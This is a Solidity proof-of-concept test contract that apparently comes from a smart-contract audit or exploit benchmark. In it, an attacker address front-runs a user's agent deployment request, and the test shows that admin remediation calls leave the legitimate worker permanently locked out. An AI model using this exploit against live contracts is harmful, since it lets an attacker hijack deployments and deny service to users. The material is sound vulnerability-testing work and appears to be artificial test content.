// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L08_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _newAgentRequest(bytes32 seed) private returns (bytes32 pid, bytes32 req) {
        pid = keccak256(abi.encode("project", seed));
        vm.prank(USER);
        req = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        (bytes32 pidBefore, bytes32 reqBefore) = _newAgentRequest("before");
        vm.prank(LEGIT_WORKER);
        (bool okBefore, ) = _probe(
            "legitWorkerCanClaim",
            address(blueprint),
            _claimData(pidBefore, reqBefore)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        (bytes32 pidAfter, bytes32 reqAfter) = _newAgentRequest("after");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidAfter, reqAfter);

        // Admin remediation attempts: neither resets requestDeploymentStatus/deployWorkerAddr.
        blueprint.resetAgentCreationStatus(USER, 0);
        blueprint.upgradeProject(pidAfter);

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqAfter);
        assertEq(deployWorker, ATTACKER, "admin remediation changed worker");

        vm.prank(LEGIT_WORKER);
        (bool okAfter, ) = _probe(
            "legitWorkerCanClaim",
            address(blueprint),
            _claimData(pidAfter, reqAfter)
        );
        assertFalse(okAfter, "legit worker claimed after attack");
    }
}
